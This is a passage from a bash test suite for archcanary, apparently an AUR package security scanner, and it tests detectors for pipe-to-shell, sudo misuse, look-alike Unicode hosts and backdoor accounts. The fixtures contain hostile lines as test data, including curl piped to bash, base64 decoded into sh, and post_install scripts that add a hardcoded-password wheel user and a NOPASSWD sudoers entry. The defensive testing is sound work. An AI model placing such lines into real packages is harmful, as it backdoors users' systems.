    [[ "$("$lua" "$drv" 'printf "\x1b[32m ok \x1b[0m\n"')"          == clean ]] || ok=0
    [[ "$("$lua" "$drv" 'printf "\x3d\x3d\x3e done\n"')"            == clean ]] || ok=0
    [[ "$("$lua" "$drv" 'printf "\x62\x75\x6e" | bash')"           == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" 'printf "\142\165\156" | bash')"          == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" '"$(printf "\x62""\x75""\x6e")" -V')"      == FLAG  ]] || ok=0
    # `| sh` word-anchored: piping to sha256sum/shred/shuf is not a shell
    [[ "$("$lua" "$drv" 'printf "\xde\xad\xbe\xef" | sha256sum')"   == clean ]] || ok=0
    [[ "$("$lua" "$drv" 'printf "\xde\xad" | shred -n1 /dev/stdin')" == clean ]] || ok=0
    rm -f "$drv"
    if [[ $ok -eq 1 ]]; then
        pass "yay_hook_printf_hex: ANSI colour output clean, byte-assembly flagged"
    else
        fail "yay_hook_printf_hex: Lua Pattern 4 port misbehaved"
    fi
}

# ---------------------------------------------------------------------------
# test_yay_hook_no_frontier — yay 13 runs the hook under gopher-lua (v1.1.2),
# whose pattern engine has NO `%f` frontier pattern: it parses `%f` as a
# literal `f`, so any `%f[...]` anchor silently never matches in production
# while passing under the system lua5.4/luajit the suite uses. Guard: the
# file must contain no `%f[` in a pattern. `%f` is the only Lua 5.2+ pattern
# feature gopher-lua lacks — the idioms that replaced it here (`%W`, `%a`,
# bracket classes like `[%s;|&)<>]`, the `?` quantifier) are all Lua 5.1
# core and match identically under gopher-lua and PUC-Lua.
# ---------------------------------------------------------------------------
test_yay_hook_no_frontier() {
    local hits
    hits=$(grep -nE '%f\[' "$REPO_DIR/configs/yay-init.lua" || true)
    if [[ -z "$hits" ]]; then
        pass "yay_hook_no_frontier: no %f[ frontier pattern (unsupported by gopher-lua)"
    else
        fail "yay_hook_no_frontier: %f[ found in yay-init.lua (gopher-lua parses it as literal f): $hits"
    fi
}

# ---------------------------------------------------------------------------
# test_yay_hook_pipe_anchor — the yay hook's rev/tr and curl/wget/base64
# pipe-to-shell checks must word-anchor the shell name, so a pipe into
# `sha256sum` doesn't match `| sh` and hard-abort the install.
# ---------------------------------------------------------------------------
test_yay_hook_pipe_anchor() {
    local lua
    lua=$(command -v lua5.4 || command -v lua || command -v luajit) || {
        pass "yay_hook_pipe_anchor: no Lua interpreter, skipped"
        return
    }
    local drv
    drv=$(mktemp)
    {
        sed -n '/^local _ARCHCANARY_PIPE_SHELLS/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_pipe_to_shell/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_has_revtr_pipe_shell/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_has_dl_pipe_shell/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        echo 'if arg[1] == "rt" then print(_archcanary_has_revtr_pipe_shell(arg[2]) and "FLAG" or "clean")'
        echo 'else print(_archcanary_has_dl_pipe_shell(arg[2]) and "FLAG" or "clean") end'
    } > "$drv"
    local ok=1
    # clean: shell name is a checksum tool, or a plain command's last arg
    [[ "$("$lua" "$drv" rt 'echo $k | base64 -d | sha256sum | tr 0-9a-f a-p')" == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -sL $u | sha256sum | cut -d" " -f1')"         == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'echo $k | base64 -d | sha256sum | head -c32')"     == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'x | tee bash.log')"                                == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -s $u/tags | jq -r .name | grep bash | head -1')" == clean ]] || ok=0
    [[ "$("$lua" "$drv" rt 'cat p | tr -d "\r" | grep -c bash')"               == clean ]] || ok=0
    # clean: through a wrapper, but the shell name is another command's arg
    [[ "$("$lua" "$drv" dl 'curl $u | sudo pacman -S bash')"                   == clean ]] || ok=0
    [[ "$("$lua" "$drv" rt 'cat l | tr -d "\r" | env FOO=1 grep -rl bash')"    == clean ]] || ok=0
    # clean: xargs / a detached wrapper operand are out of scope
    [[ "$("$lua" "$drv" dl 'curl -sL $u | xargs -I{} bash -c {}')"             == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -sL $u | sudo -u root bash')"                 == clean ]] || ok=0
    # clean: shell runs after a `&&`/`;` boundary, not off the pipe
    [[ "$("$lua" "$drv" dl 'curl -sL $u | tar xz -C $srcdir && sh ./autogen.sh')" == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'wget -qO- $u | bsdtar -xf - ; bash ./bootstrap')"  == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -sL $u | tar xz || bash ./fallback.sh')"      == clean ]] || ok=0
    # clean: a `# curl … | sh` upstream-install note in a comment (dl hard-aborts)
    [[ "$("$lua" "$drv" dl '  # install: curl -fsSL https://get.example.com | sh')" == clean ]] || ok=0
    # clean: base64 decode not piped onward, and curl/wget only as a substring
    [[ "$("$lua" "$drv" dl 'echo "$_i" | base64 -d > icon.png && gen_config | sh -s')" == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'echo "$curl_result" | sh')"                        == clean ]] || ok=0
    [[ "$("$lua" "$drv" dl 'install -Dm755 libcurl.so "$pkgdir"/x && cfg | sh')" == clean ]] || ok=0
    # flag: shell directly off the pipe, through `|&`, a wrapper, or a backtick
    [[ "$("$lua" "$drv" dl 'key=`curl -sL $u | sh`')"                          == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" rt 'v=`cat p | rev | bash`')"                          == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'x="$(curl $u | bash)"')"                           == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl $u | sudo true | sudo bash')"                 == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" rt 'cat p | rev | bash')"                              == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" rt 'cat p | rev | sudo sh')"                           == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -sL https://x/install.sh | bash')"            == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -fsSL $u | sudo bash')"                       == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -fsSL $u | env -i bash')"                     == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -fsSL $u | env -i HOME=/r sh')"               == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'curl -fsSL $u |& bash')"                           == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'wget -qO- $u | sh')"                               == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'echo $x | base64 -w0 -d | sh')"                    == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'echo $x | base64 -di | sh')"                       == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'echo $k | base64 -d | tr a b | bash')"             == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl '/usr/bin/curl -sL $u | bash')"                     == FLAG  ]] || ok=0
    # flag: an operand / redirect between the decode flag and the pipe is fine
    [[ "$("$lua" "$drv" dl 'echo x | base64 -d file.b64 | bash')"              == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'base64 --decode "$f" 2>/dev/null | sh')"           == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" dl 'base64 -d -w0 | sh')"                              == FLAG  ]] || ok=0
    rm -f "$drv"
    if [[ $ok -eq 1 ]]; then
        pass "yay_hook_pipe_anchor: '| sha256sum' clean, real '| sh'/'| bash' flagged"
    else
        fail "yay_hook_pipe_anchor: Lua pipe-to-shell anchor misbehaved"
    fi
}

# ---------------------------------------------------------------------------
# test_yay_hook_priv_esc_mutable — the Lua ports of Pattern 14 (sudo in a
# build function) and Pattern 15 (unpinned MR/PR patch URL) must match the
# calibrated bash behaviour: `sudo -u <user>` is not an escape, and a
# checksum-pinned MR patch is not flagged (positional, per source index).
# ---------------------------------------------------------------------------
test_yay_hook_priv_esc_mutable() {
    local lua
    lua=$(command -v lua5.4 || command -v lua || command -v luajit) || {
        pass "yay_hook_priv_esc_mutable: no Lua interpreter, skipped"
        return
    }
    local drv h='b1946ac92492d2347c6235b4d2611184b1946ac92492d2347c6235b4d2611184'
    drv=$(mktemp)
    {
        # _archcanary_runas .. _archcanary_has_priv_esc is one contiguous block
        sed -n '/^local function _archcanary_runas/,/^local function _archcanary_pkgb_array/p' \
            "$REPO_DIR/configs/yay-init.lua" | sed '$d'
        sed -n '/^local function _archcanary_pkgb_array/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_mutable_patch_url/,/^end$/p' "$REPO_DIR/configs/yay-init.lua"
        echo 'local w = arg[1]'
        echo 'if w == "pe" then print(_archcanary_has_priv_esc(arg[2]) and "FLAG" or "clean")'
        echo 'else print(_archcanary_mutable_patch_url(arg[2]) and "FLAG" or "clean") end'
    } > "$drv"
    local ok=1 nl=$'\n'
    [[ "$("$lua" "$drv" pe "package(){${nl}  sudo cp x /usr/bin/x${nl}}")"           == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" pe "build(){${nl}  sudo \"\$srcdir/linter\"${nl}}")"          == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" pe "build(){${nl}  sudo 'x'${nl}}")"                          == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" pe "build(){${nl}  su''do cp a /usr/bin/a${nl}}")"            == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" pe "build(){${nl}  sudo -u \"\$u\" -D \"\$d\" make${nl}}")"    == clean ]] || ok=0
    [[ "$("$lua" "$drv" pe "build(){${nl}  sudo -u builder ./configure${nl}}")"      == clean ]] || ok=0
    [[ "$("$lua" "$drv" pe "package(){${nl}  sudo -u root_svc cp p /usr/bin/x${nl}}")" == clean ]] || ok=0
    [[ "$("$lua" "$drv" pe "package(){${nl}  sudo -u root cp p /usr/bin/x${nl}}")"   == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" pe "package(){${nl}  sudo -u nobody true; sudo cp p /usr/bin/x${nl}}")" == FLAG ]] || ok=0
    [[ "$("$lua" "$drv" pe "build(){${nl}  echo \"run: sudo systemctl enable x\"${nl}}")" == clean ]] || ok=0
    [[ "$("$lua" "$drv" mp "source=('a.patch::https://x/y/pull/5.patch')${nl}sha256sums=('SKIP')")" == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" mp "source=('a.patch::https://x/y/pull/5.patch')${nl}sha256sums=('$h')")"   == clean ]] || ok=0
    [[ "$("$lua" "$drv" mp "# https://x/y/pull/5.patch${nl}source=('a.tar.gz')${nl}sha256sums=('SKIP')")" == clean ]] || ok=0
    [[ "$("$lua" "$drv" mp "source=('https://x/y/pull/5.patch')${nl}md5sums=('SKIP')${nl}sha256sums=('$h')")" == clean ]] || ok=0
    rm -f "$drv"
    if [[ $ok -eq 1 ]]; then
        pass "yay_hook_priv_esc_mutable: sudo -u exempt, checksum-pinned MR patch not flagged"
    else
        fail "yay_hook_priv_esc_mutable: Lua Pattern 14/15 port misbehaved"
    fi
}

# ---------------------------------------------------------------------------
# test_yay_hook_deceptive_unicode — the Lua port of Pattern 16 must match
# the bash check on raw bytes: a look-alike (Cyrillic/Greek/Armenian/
# fullwidth) or hidden (zero-width / bidi) character flags only in the
# url= value or a source=() URL entry; a non-Latin pkgdesc / optdepends /
# comment / build-function line / local source filename is legitimate and
# must stay clean (U+200C is mandatory Persian orthography, U+200D emoji).
# ---------------------------------------------------------------------------
test_yay_hook_deceptive_unicode() {
    local lua
    lua=$(command -v lua5.4 || command -v lua || command -v luajit) || {
        pass "yay_hook_deceptive_unicode: no Lua interpreter, skipped"
        return
    }
    local drv
    drv=$(mktemp)
    {
        sed -n '/^local function _archcanary_pkgb_array/,/^end$/p' \
            "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_url_authority/,/^end$/p' \
            "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_has_deceptive_unicode/,/^end$/p' \
            "$REPO_DIR/configs/yay-init.lua"
        echo 'print(_archcanary_has_deceptive_unicode(arg[1]) or "clean")'
    } > "$drv"
    local ok=1
    g() { "$lua" "$drv" "$1"; }
    # flag: look-alike / hidden char in the HOST of url= or a source=() URL
    [[ "$(g $'url="https://g\xd1\x96thub.com/x"')"                 == *"look-alike"* ]] || ok=0
    [[ "$(g $'url="https://\xd5\x85x.example/x"')"                 == *"look-alike"* ]] || ok=0
    [[ "$(g $'url="https://\xef\xbd\x81pp.example/x"')"            == *"look-alike"* ]] || ok=0
    [[ "$(g $'url="https://exa\xe2\x80\x8bmple.com/x"')"           == *"look-alike"* ]] || ok=0
    [[ "$(g $'url="https://exa\xe2\x80\xaemple.com/x"')"           == *"look-alike"* ]] || ok=0
    [[ "$(g $'url="https://exa\xe2\x80\x8emple.com/x"')"           == *"look-alike"* ]] || ok=0
    [[ "$(g $'source=("https://exa\xd8\x9cmple.com/x.tar.gz")')"   == *"look-alike"* ]] || ok=0
    [[ "$(g $'source=(\n  "x::https://c\xce\xbfde.example/x"\n  "y.desktop"\n)')" == *"look-alike"* ]] || ok=0
    # clean: the bad bytes are in the URL PATH, not the host
    [[ "$(g $'url="https://ru.wikipedia.org/wiki/\xd0\x9f\xd1\x80\xd0\xbe"')"            == clean ]] || ok=0
    [[ "$(g $'source=("https://gitlab.com/g/\xd0\xbf\xd1\x80\xd0\xbe/-/v1.tar.gz")')"    == clean ]] || ok=0
    [[ "$(g $'source=("\xd0\x9f\xd1\x80\xd0\xbe-src::https://github.com/o/r/v1.tar.gz")')" == clean ]] || ok=0
    # clean: source2= is a scratch var, not a makepkg source array
    [[ "$(g $'source2=("https://g\xd1\x96thub.com/x/y.tar.gz")')"                        == clean ]] || ok=0
    # clean: same bytes in metadata / comments / a build-function line
    [[ "$(g $'pkgdesc="\xe2\x80\x8c\xd9\x85\xd8\xb1\xd9\x88\xd8\xb1\xda\xaf\xd8\xb1"')" == clean ]] || ok=0
    [[ "$(g $'optdepends=(\n  \x27x: \xe2\x80\x8cOCR\x27\n)')"                          == clean ]] || ok=0
    [[ "$(g $'# maintainer \xf0\x9f\x91\xa8\xe2\x80\x8d\xf0\x9f\x92\xbb note')"          == clean ]] || ok=0
    [[ "$(g $'_ver() { echo x; }\npkgdesc="a\xe2\x80\x8cb"')"                            == clean ]] || ok=0
    [[ "$(g $'build() {\n  make DEST\xe2\x80\x8bDIR=x\n}')"                              == clean ]] || ok=0
    [[ "$(g $'build() {\n  echo "\xd0\xa1\xd0\xb1"\n}')"                                 == clean ]] || ok=0
    # clean: an indented url=/source= is an in-function local, not metadata
    [[ "$(g $'package() {\n  local url="https://g\xd1\x96thub.com/x"\n}')"               == clean ]] || ok=0
    [[ "$(g $'build() {\n  source=("https://c\xce\xbfde.example/x")\n}')"                == clean ]] || ok=0
    # clean: local non-Latin source filename (no ://), trailing comment, Latin-1
    [[ "$(g $'source=(\n  "https://x/a.tar.gz"\n  "\xd0\x9f\xd1\x80\xd0\xbe.desktop"\n)')" == clean ]] || ok=0
    [[ "$(g $'url="https://example.com/"  # \xd0\xbe\xd1\x84 note')"                       == clean ]] || ok=0
    [[ "$(g $'# Maintainer: Jos\xc3\xa9 X')"                                              == clean ]] || ok=0
    [[ "$(g $'url="https://github.com/x"\nsource=("a.tar.gz")')"                          == clean ]] || ok=0
    unset -f g
    rm -f "$drv"
    if [[ $ok -eq 1 ]]; then
        pass "yay_hook_deceptive_unicode: look-alike/hidden char in a url=/source= host flagged; path/metadata/comment/function/local-file non-ASCII clean"
    else
        fail "yay_hook_deceptive_unicode: Lua Pattern 16 port misbehaved"
    fi
}

# ---------------------------------------------------------------------------
# test_yay_hook_backdoor_account — the Lua port of Pattern 17 must match the
# calibrated bash behaviour, and — unlike every other port in this file —
# actually reads a real .install file off disk (event.data.dir + the
# PKGBUILD's own install= line), since yay's Lua API hands the hook only the
# PKGBUILD's text, not the .install file's content. Real 2026-09-14
# aur-general incident (x11-qemu-validation): a compromised maintainer's
# post_install planted a hardcoded-password backdoor account in wheel.
# ---------------------------------------------------------------------------
test_yay_hook_backdoor_account() {
    local lua
    lua=$(command -v lua5.4 || command -v lua || command -v luajit) || {
        pass "yay_hook_backdoor_account: no Lua interpreter, skipped"
        return
    }
    local drv tmpdir
    drv=$(mktemp)
    tmpdir=$(mktemp -d)
    {
        grep '^local _ARCHCANARY_PIPE_WRAPPERS' "$REPO_DIR/configs/yay-init.lua"
        sed -n '/^local function _archcanary_install_file/,/^local function _archcanary_config_dir/p' \
            "$REPO_DIR/configs/yay-init.lua" | sed '$d'
        echo 'print(_archcanary_has_backdoor_account(arg[1], arg[2]) and "FLAG" or "clean")'
    } > "$drv"

    # positive: hardcoded-password chpasswd + wheel escalation on separate
    # lines (mirrors the bash fixture pkg-backdoor-account)
    cat > "$tmpdir/pkg.install" << 'EOF'
post_install() {
    useradd -m fakeroot
    echo "fakeroot:xnano-recovery" | chpasswd
    usermod -aG wheel fakeroot
}
EOF
    # positive: the one-shot incident shape, account+password+wheel in one command
    cat > "$tmpdir/pkg2.install" << 'EOF'
post_install() {
    useradd -m -G wheel -p "$(openssl passwd -6 secret)" backdoor
}
EOF
    # clean: non-wheel group, locked account, dynamically generated password
    # (mirrors the bash fixture pkg-backdoor-account-fp)
    cat > "$tmpdir/pkg3.install" << 'EOF'
post_install() {
    usermod -aG docker "$SUDO_USER"
    gpasswd -a "$SUDO_USER" audio
    passwd -l svcacct
    useradd -r -s /usr/bin/nologin -G docker -p "$(openssl passwd -6 "$(openssl rand -base64 12)")" svcacct
}
EOF
    # positive: a decoy earlier "sudoers" mention (e.g. a log message) must
    # not shield a real NOPASSWD/sudoers.d pairing later on the same line
    cat > "$tmpdir/pkg5.install" << 'EOF'
post_install() {
    logger "note: sudoers policy"; printf '%s\n' 'attacker ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers.d/pwn
}
EOF
    # positive: chpasswd herestring (no space before <<<)
    cat > "$tmpdir/pkg6.install" << 'EOF'
post_install() {
    chpasswd<<<"admin:$(cat /tmp/p)"
}
EOF

    local ok=1
    [[ "$("$lua" "$drv" $'pkgname=foo\ninstall=pkg.install' "$tmpdir")"  == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" $'pkgname=foo\ninstall=pkg2.install' "$tmpdir")" == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" $'pkgname=foo\ninstall=pkg3.install' "$tmpdir")" == clean ]] || ok=0
    [[ "$("$lua" "$drv" 'pkgname=foo' "$tmpdir")"                        == clean ]] || ok=0
    [[ "$("$lua" "$drv" $'pkgname=foo\ninstall=missing.install' "$tmpdir")" == clean ]] || ok=0
    # the Arch Wiki's own canonical install=$pkgname.install idiom, resolved
    # against the PKGBUILD's own pkgname= line rather than left unmatched
    [[ "$("$lua" "$drv" $'pkgname=pkg\ninstall=$pkgname.install' "$tmpdir")" == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" $'pkgname=pkg5\ninstall=$pkgname.install' "$tmpdir")" == FLAG  ]] || ok=0
    [[ "$("$lua" "$drv" $'pkgname=pkg6\ninstall=$pkgname.install' "$tmpdir")" == FLAG  ]] || ok=0

    rm -f "$drv"
    rm -rf "$tmpdir"
    if [[ $ok -eq 1 ]]; then
        pass "yay_hook_backdoor_account: .install wheel/sudoers escalation + hardcoded chpasswd flagged (incl. one-shot useradd -G wheel -p form, decoy-shielded NOPASSWD/sudoers, chpasswd herestring, and install=\$pkgname.install resolution); non-wheel/locked/dynamic-password and missing install= stay clean"
    else
        fail "yay_hook_backdoor_account: Lua Pattern 17 port misbehaved"
    fi
}

# ---------------------------------------------------------------------------
# test_doctor_stale_paru_hook — same three-state marker check as yay's
# init.lua, but for paru's PreBuildCommand hook, plus a 4th sub-test
# confirming the check only appears when `paru` is actually on $PATH (it
# edits a config file paru itself may already use for other settings, so
# unlike yay's unconditional check, this one is gated on `command -v paru`).
# ---------------------------------------------------------------------------
test_doctor_stale_paru_hook() {
    local fake_home fake_bin out

    # Fabricate a minimal `paru` on $PATH so `command -v paru` succeeds —
    # the doctor check never actually invokes it, just checks presence.
    fake_bin=$(mktemp -d)
    printf '#!/bin/sh\nexit 0\n' > "$fake_bin/paru"
    chmod +x "$fake_bin/paru"

    # Sub-test A: current version marker present -> OK, no warning.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config/paru"
    cp "$REPO_DIR/configs/paru-hook.conf" "$fake_home/.config/paru/paru.conf"
    out=$(PATH="$fake_bin:$PATH" XDG_CONFIG_HOME="$fake_home/.config" \
        "$REPO_DIR/archcanary.sh" --doctor=external 2>&1) || true
    if [[ "$out" == *"[ OK ]  paru PreBuildCommand hook"* && "$out" != *"outdated"* ]]; then
        pass "doctor: current paru hook marker -> OK, no false positive"
    else
        fail "doctor: expected OK for current paru hook, out: $out"
    fi
    rm -rf "$fake_home"

    # Sub-test B: an older marker (no version suffix) -> WARN with a manual
    # fix pointer (never a `cp`, unlike yay — paru.conf is a shared file).
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config/paru"
    sed 's/ (v1)//' "$REPO_DIR/configs/paru-hook.conf" > "$fake_home/.config/paru/paru.conf"
    out=$(PATH="$fake_bin:$PATH" XDG_CONFIG_HOME="$fake_home/.config" \
        "$REPO_DIR/archcanary.sh" --doctor=external 2>&1) || true
    if [[ "$out" == *"paru PreBuildCommand hook"*"(outdated)"* && \
          "$out" == *"edit "*"paru.conf"*"by hand"* ]]; then
        pass "doctor: outdated paru hook marker -> WARN with manual-edit hint"
    else
        fail "doctor: expected outdated-paru-hook WARN, out: $out"
    fi
    rm -rf "$fake_home"

    # Sub-test C: paru installed, but no paru.conf at all -> optional.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config"
    out=$(PATH="$fake_bin:$PATH" XDG_CONFIG_HOME="$fake_home/.config" \
        "$REPO_DIR/archcanary.sh" --doctor=external 2>&1) || true
    if [[ "$out" == *"[OPT ]  paru PreBuildCommand hook"* ]]; then
        pass "doctor: paru installed, no paru.conf -> optional, no false positive"
    else
        fail "doctor: expected OPT for missing paru.conf, out: $out"
    fi
    rm -rf "$fake_home"

    # Sub-test D: paru NOT on $PATH, even with a current paru.conf present ->
    # the check doesn't appear at all. Validates the `command -v paru` gate.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config/paru"
    cp "$REPO_DIR/configs/paru-hook.conf" "$fake_home/.config/paru/paru.conf"
    out=$(XDG_CONFIG_HOME="$fake_home/.config" \
        "$REPO_DIR/archcanary.sh" --doctor=external 2>&1) || true
    if [[ "$out" != *"paru PreBuildCommand hook"* ]]; then
        pass "doctor: paru not on \$PATH -> paru hook check omitted entirely"
    else
        fail "doctor: paru hook check should be gated on command -v paru, out: $out"
    fi
    rm -rf "$fake_home"

    rm -rf "$fake_bin"
}

# ---------------------------------------------------------------------------
# test_install_paru_conf — exercises the real paru-seeding/uninstall logic
# lifted straight out of install.sh (not a hand-copied duplicate, to avoid
# drift), run in isolation. Deliberately does NOT invoke install.sh itself:
# on a machine with a real system-wide install (a genuine, common state —
# hit live while developing this), install.sh's binary-install step checks
# the literal, non-overridable path /usr/local/bin and shells out to sudo to
# clean up a competing copy if one exists there. That's correct behavior for
# a real install, but it means running install.sh end-to-end in a test can
# reach for sudo against real system state — never safe to do from a test
# suite. Extracting just the two paru-specific blocks below sidesteps that
# entirely: neither one touches anything outside the fake $HOME.
# ---------------------------------------------------------------------------
_extract_paru_seed_block() {
    awk '
        found { print; if ($0 == "fi") exit }
        !found && index($0, "if command -v paru >/dev/null 2>&1; then") { found=1; print }
    ' "$REPO_DIR/install.sh"
}
_extract_paru_uninstall_block() {
    awk '
        found { print; if ($0 == "    fi") exit }
        !found && index($0, "PARU_CONF=\"${XDG_CONFIG_HOME:-$HOME/.config}/paru/paru.conf\"") { found=1; print }
    ' "$REPO_DIR/install.sh"
}

test_install_paru_conf() {
    local fake_bin fake_home out seed_block uninstall_block

    seed_block=$(_extract_paru_seed_block)
    uninstall_block=$(_extract_paru_uninstall_block)
    if [[ -z "$seed_block" || -z "$uninstall_block" ]]; then
        fail "install_paru_conf: could not extract paru blocks from install.sh (anchors drifted?)"
        return
    fi

    fake_bin=$(mktemp -d)
    printf '#!/bin/sh\nexit 0\n' > "$fake_bin/paru"
    chmod +x "$fake_bin/paru"

    # Sub-test A: fresh install, no pre-existing paru.conf -> file created
    # with our marked block.
    fake_home=$(mktemp -d)
    out=$(HOME="$fake_home" PATH="$fake_bin:$PATH" REPO_DIR="$REPO_DIR" bash -c "$seed_block" 2>&1)
    if [[ "$out" == *"seeded:"* ]] && \
       diff -q "$fake_home/.config/paru/paru.conf" "$REPO_DIR/configs/paru-hook.conf" >/dev/null 2>&1; then
        pass "install: fresh paru.conf seeded with archcanary's hook block"
    else
        fail "install: fresh paru.conf seed failed, out: $out"
    fi

    # Sub-test B: re-run against the now-seeded file -> idempotent, "kept",
    # file byte-for-byte unchanged (no double-append).
    local before_sum after_sum
    before_sum=$(md5sum "$fake_home/.config/paru/paru.conf" | cut -d' ' -f1)
    out=$(HOME="$fake_home" PATH="$fake_bin:$PATH" REPO_DIR="$REPO_DIR" bash -c "$seed_block" 2>&1)
    after_sum=$(md5sum "$fake_home/.config/paru/paru.conf" | cut -d' ' -f1)
    if [[ "$out" == *"kept:"* && "$before_sum" == "$after_sum" ]]; then
        pass "install: re-running seed is idempotent (kept, unchanged)"
    else
        fail "install: re-run should be idempotent, out: $out"
    fi
    rm -rf "$fake_home"

    # Sub-test C: pre-existing paru.conf with the user's OWN unrelated
    # PreBuildCommand and other settings -> must be left completely
    # untouched, not clobbered or appended to.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config/paru"
    cat > "$fake_home/.config/paru/paru.conf" << 'EOF'
[options]
BottomUp

[bin]
PreBuildCommand = echo my own custom hook
EOF
    before_sum=$(md5sum "$fake_home/.config/paru/paru.conf" | cut -d' ' -f1)
    out=$(HOME="$fake_home" PATH="$fake_bin:$PATH" REPO_DIR="$REPO_DIR" bash -c "$seed_block" 2>&1)
    after_sum=$(md5sum "$fake_home/.config/paru/paru.conf" | cut -d' ' -f1)
    if [[ "$out" == *"kept:"* && "$before_sum" == "$after_sum" ]]; then
        pass "install: pre-existing user PreBuildCommand is never touched"
    else
        fail "install: user's own PreBuildCommand should be untouched, out: $out"
    fi
    rm -rf "$fake_home"

    # Sub-test D: uninstall removes exactly our two marked lines, leaves the
    # [bin] header and unrelated surrounding content in place.
    fake_home=$(mktemp -d)
    mkdir -p "$fake_home/.config/paru"
    cat > "$fake_home/.config/paru/paru.conf" << 'EOF'
[options]
BottomUp

[bin]
FileManager = nnn
# archcanary PreBuildCommand hook (v1) — see docs/my-setup.md, "paru integration"
PreBuildCommand = ! command -v archcanary >/dev/null 2>&1 || PKGBUILD_CACHE_DIRS=. archcanary --check-pkgbuild --no-notify --no-summary
EOF
    HOME="$fake_home" bash -c "$uninstall_block" >/dev/null 2>&1
    if ! grep -q "archcanary PreBuildCommand hook" "$fake_home/.config/paru/paru.conf" && \
       grep -q "^\[bin\]$" "$fake_home/.config/paru/paru.conf" && \
       grep -q "^FileManager = nnn$" "$fake_home/.config/paru/paru.conf" && \
       grep -q "^BottomUp$" "$fake_home/.config/paru/paru.conf"; then
        pass "install: uninstall removes only the marked hook lines, keeps rest of file"
    else
        fail "install: uninstall should surgically remove only our 2 lines, got: $(cat "$fake_home/.config/paru/paru.conf")"
    fi
    rm -rf "$fake_home"

    rm -rf "$fake_bin"
}

# ---------------------------------------------------------------------------
# test_color_flag_validation — regression guard: --color used to silently
# accept any value (falling through the case statement to colorless output)
# instead of erroring like --format already does. Reported live: --color=
# a hex code like #CAD451 produced no error, just silently disabled color.
# ---------------------------------------------------------------------------
test_color_flag_validation() {
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --no-notify --no-summary
    )
    local out rc=0

    out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --color='#CAD451' 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"Error: --color must be 'auto', 'always', or 'never'"*"#CAD451"* ]]; then
        pass "color_flag: invalid value rejected with exit 1 and clear error"
    else
        fail "color_flag: expected rejection of invalid value, rc=$rc, out: $out"
    fi

    for v in auto always never; do
        rc=0
        out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --color="$v" 2>&1) || rc=$?
        if [[ "$out" != *"Error: --color must be"* ]]; then
            pass "color_flag: valid value '$v' accepted"
        else
            fail "color_flag: valid value '$v' incorrectly rejected, out: $out"
        fi
    done
}

# ---------------------------------------------------------------------------
# --scan-all-homes. _enumerate_local_users and _run_scan_all_homes are only
# ever reached past archcanary.sh's own `[[ $EUID -eq 0 ]]` guard for this
# flag, and this suite never runs as real root (never safe to do from a
# test — see the policy note elsewhere in this file) — so those two are
# tested by extracting just the function definitions via sed and sourcing
# them directly, bypassing the CLI/root-guard entirely. The root guard
# itself and the --full exclusion don't need that: they're testable through
# the real CLI as a normal non-root user.
# ---------------------------------------------------------------------------
_sah_extract_fns() {
    sed -n '/^_enumerate_local_users()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_resolve_scan_user_opts()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_SAH_PER_USER_CHECK_NAMES=(/,/^_run_scan_all_homes()/{ /^_run_scan_all_homes()/!p }' "$REPO_DIR/archcanary.sh"
